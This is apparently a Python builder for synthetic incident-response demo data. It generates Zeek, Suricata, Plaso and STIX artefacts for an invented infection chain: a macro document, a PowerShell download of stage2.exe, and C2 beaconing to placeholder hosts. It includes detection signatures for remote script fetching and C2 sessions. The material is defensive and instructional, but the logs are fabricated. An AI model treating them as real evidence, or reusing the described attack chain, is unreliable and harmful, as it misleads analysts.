# 198.51.100.7, the implant beacons to c2.example.net (198.51.100.9). Times are UTC on 2026-11-27.
DEMO_DAY = datetime(2026, 11, 27, tzinfo=timezone.utc)
WS01, STAGING, C2_IP, C2_DOMAIN = "10.0.0.5", "198.51.100.7", "198.51.100.9", "c2.example.net"


def _t(h: int, m: int, s: float = 0) -> float:
    return DEMO_DAY.timestamp() + h * 3600 + m * 60 + s


def _zeek_tsv(path: str, fields: list[str], rows: list[list[str]]) -> str:
    head = ["#separator \\x09", "#set_separator\t,", "#empty_field\t(empty)", "#unset_field\t-", f"#path\t{path}",
            "#open\t2026-11-27-09-55-00", "#fields\t" + "\t".join(fields),
            "#types\t" + "\t".join("string" for _ in fields)]
    return "\n".join(head + ["\t".join(r) for r in rows] + ["#close\t2026-11-27-11-00-00"]) + "\n"


def zeek_logs_zip(payload_sha256: str) -> bytes:
    """A zipped Zeek log directory (TSV format) for the demo story. Written by this builder, not by Zeek."""
    import io
    import zipfile

    conn_f = ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "proto", "service", "duration",
              "orig_bytes", "resp_bytes", "conn_state", "history"]
    conn = [[f"{_t(10, 5, 1):.6f}", "CdemoA", WS01, "49711", STAGING, "80", "tcp", "http", "0.8", "180", "2400", "SF", "ShADadFf"],
            [f"{_t(10, 5, 40):.6f}", "CdemoB", WS01, "49712", STAGING, "80", "tcp", "http", "1.9", "190", "98304", "SF", "ShADadFf"]]
    conn += [[f"{_t(10, 12) + 300 * i + (i % 3) * 2:.6f}", f"Cbeacon{i}", WS01, str(49800 + i), C2_IP, "443", "tcp", "ssl",
              "0.6", "420", "1310", "SF", "ShADadFf"] for i in range(10)]
    dns_f = ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "proto", "query", "qtype_name",
             "rcode_name", "answers"]
    dns = [[f"{_t(10, 11, 58):.6f}", "Dd1", WS01, "53311", "10.0.0.1", "53", "udp", C2_DOMAIN, "A", "NOERROR", C2_IP]]
    http_f = ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "method", "host", "uri", "user_agent",
              "status_code", "resp_mime_types"]
    http = [[f"{_t(10, 5, 1):.6f}", "CdemoA", WS01, "49711", STAGING, "80", "GET", STAGING, "/a",
             "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1", "200", "text/plain"],
            [f"{_t(10, 5, 40):.6f}", "CdemoB", WS01, "49712", STAGING, "80", "GET", STAGING, "/stage2.exe",
             "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1", "200",
             "application/x-dosexec"]]
    ssl_f = ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "version", "server_name", "established"]
    ssl = [[f"{_t(10, 12):.6f}", "Cbeacon0", WS01, "49800", C2_IP, "443", "TLSv12", C2_DOMAIN, "T"]]
    files_f = ["ts", "fuid", "tx_hosts", "rx_hosts", "source", "mime_type", "filename", "seen_bytes", "md5", "sha1", "sha256"]
    files = [[f"{_t(10, 5, 41):.6f}", "Fdemo1", STAGING, WS01, "HTTP", "application/x-dosexec", "stage2.exe", "98304",
              "-", "-", payload_sha256]]
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, text in [("conn.log", _zeek_tsv("conn", conn_f, conn)), ("dns.log", _zeek_tsv("dns", dns_f, dns)),
                           ("http.log", _zeek_tsv("http", http_f, http)), ("ssl.log", _zeek_tsv("ssl", ssl_f, ssl)),
                           ("files.log", _zeek_tsv("files", files_f, files))]:
            zf.writestr(f"zeek/{name}", text)
    return buf.getvalue()


def suricata_eve() -> bytes:
    """EVE JSON for the demo story. Signatures use local SIDs (9000001+) written for this demo."""
    import json as _json

    def ev(ts: float, et: str, **kw):
        stamp = datetime.fromtimestamp(ts, timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f+0000")
        return _json.dumps({"timestamp": stamp, "flow_id": int(ts), "in_iface": "eth0", "event_type": et,
                            "src_ip": WS01, "src_port": kw.pop("sport", 49711), "dest_ip": kw.pop("dst", STAGING),
                            "dest_port": kw.pop("dport", 80), "proto": "TCP", **kw})

    def alert(sid, sig, sev, cat, techniques):
        return {"action": "allowed", "gid": 1, "signature_id": sid, "rev": 1, "signature": sig, "category": cat,
                "severity": sev, "metadata": {"mitre_technique_id": techniques}}

    lines = [
        ev(_t(10, 5, 1), "http", http={"hostname": STAGING, "url": "/a", "http_method": "GET", "status": 200,
                                       "http_user_agent": "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1"}),
        ev(_t(10, 5, 1), "alert", alert=alert(9000001, "LOCAL DEMO PowerShell user agent fetching remote script", 2,
                                              "Potentially Bad Traffic", ["T1059.001", "T1105"])),
        ev(_t(10, 5, 40), "alert", sport=49712, alert=alert(9000002, "LOCAL DEMO Windows executable downloaded from raw IP",
                                                            1, "Potential Corporate Privacy Violation", ["T1105"])),
        ev(_t(10, 5, 41), "fileinfo", sport=49712, fileinfo={"filename": "/stage2.exe", "magic": "PE32 executable",
                                                             "size": 98304, "state": "CLOSED"}),
        ev(_t(10, 11, 58), "dns", sport=53311, dst="10.0.0.1", dport=53,
           dns={"type": "query", "rrname": C2_DOMAIN, "rrtype": "A"}),
        ev(_t(10, 12), "tls", sport=49800, dst=C2_IP, dport=443, tls={"sni": C2_DOMAIN, "version": "TLS 1.2"}),
    ]
    for i in range(3):
        lines.append(ev(_t(10, 12) + 300 * i, "alert", sport=49800 + i, dst=C2_IP, dport=443,
                        alert=alert(9000003, "LOCAL DEMO TLS session to watchlisted C2 domain", 1,
                                    "A Network Trojan was detected", ["T1071.001", "T1573"])))
    return ("\n".join(lines) + "\n").encode()


def plaso_jsonl() -> bytes:
    """psort json_line output for the demo story (written by this builder, not by Plaso)."""
    import json as _json

    def ev(ts: float, desc: str, dtype: str, parser: str, display: str, msg: str, **kw):
        return _json.dumps({"__container_type__": "event", "timestamp": int(ts * 1_000_000),
                            "datetime": datetime.fromtimestamp(ts, timezone.utc).isoformat(),
                            "timestamp_desc": desc, "data_type": dtype, "parser": parser, "display_name": display,
                            "hostname": "WS01", "message": msg, **kw})

    return ("\n".join([
        ev(_t(9, 58, 12), "Last Visited Time", "chrome:history:page_visited", "sqlite/chrome_27_history",
           r"OS:C:\Users\j.smith\AppData\Local\Google\Chrome\User Data\Default\History",
           f"http://{STAGING}/invoice_7731.docm (Invoice 7731) [count: 1] Type: [LINK]", username="j.smith"),
        ev(_t(9, 58, 20), "Creation Time", "fs:stat", "filestat", r"NTFS:\Users\j.smith\Downloads\invoice_7731.docm",
           r"NTFS:\Users\j.smith\Downloads\invoice_7731.docm Type: file"),
        ev(_t(10, 5, 42), "Creation Time", "fs:stat", "filestat", r"NTFS:\Users\Public\stage2.exe",
           r"NTFS:\Users\Public\stage2.exe Type: file"),
        ev(_t(10, 6, 30), "Last Time Executed", "windows:prefetch:execution", "prefetch",
           r"NTFS:\Windows\Prefetch\STAGE2.EXE-1A2B3C4D.pf",
           r"Prefetch [STAGE2.EXE] was executed - run count 1 path hints: \USERS\PUBLIC\STAGE2.EXE"),
        ev(_t(10, 9, 30), "Creation Time", "fs:stat", "filestat", r"NTFS:\Users\Public\m.exe",
           r"NTFS:\Users\Public\m.exe Type: file"),
    ]) + "\n").encode()


def demo_stix_feed(payload_sha256: str) -> dict:
    def ind(i, pattern, name, conf):
        return {"type": "indicator", "spec_version": "2.1", "id": f"indicator--d0000000-0000-4000-8000-00000000000{i}",
                "created": "2026-11-20T00:00:00Z", "modified": "2026-11-20T00:00:00Z", "name": name,
                "pattern": pattern, "pattern_type": "stix", "valid_from": "2026-11-20T00:00:00Z",
                "confidence": conf, "indicator_types": ["malicious-activity"]}

    return {"type": "bundle", "id": "bundle--d0000000-0000-4000-8000-000000000000", "objects": [
        ind(1, f"[ipv4-addr:value = '{STAGING}']", "Demo staging server", 80),
        ind(2, f"[domain-name:value = '{C2_DOMAIN}']", "Demo C2 domain", 90),
        ind(3, f"[ipv4-addr:value = '{C2_IP}']", "Demo C2 address", 85),
        ind(4, "[ipv4-addr:value = '203.0.113.50']", "Demo SSH brute-force source", 70),
        ind(5, f"[file:hashes.'SHA-256' = '{payload_sha256}']", "Demo stage-2 payload", 95),
    ]}
